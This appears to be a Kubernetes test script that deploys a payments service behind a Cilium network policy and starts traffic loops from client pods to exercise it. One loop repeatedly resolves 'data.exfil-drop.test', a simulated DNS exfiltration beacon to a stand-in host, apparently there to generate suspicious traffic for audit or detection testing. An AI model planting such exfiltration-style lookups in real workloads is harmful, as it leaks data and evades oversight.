source "$ROOT/lib/apps.sh"
make_ns audit
web audit payments
for c in checkout reporting batch; do client audit $c; done
wait_ready audit
kubectl apply -f - >/dev/null <<'EOF'
apiVersion: cilium.io/v2
kind: CiliumNetworkPolicy
metadata: {name: payments, namespace: audit}
spec:
  endpointSelector: {matchLabels: {app: payments}}
  ingress:
  - fromEndpoints: [{matchLabels: {app: checkout}}]
EOF
loop() { kubectl exec -n audit "$1" -- sh -c "(while true; do $2; sleep 3; done) >/dev/null 2>&1 &"; }
loop checkout 'curl -s -m 1 http://payments'
loop reporting 'curl -s -m 1 http://payments'
loop batch 'nslookup data.exfil-drop.test'
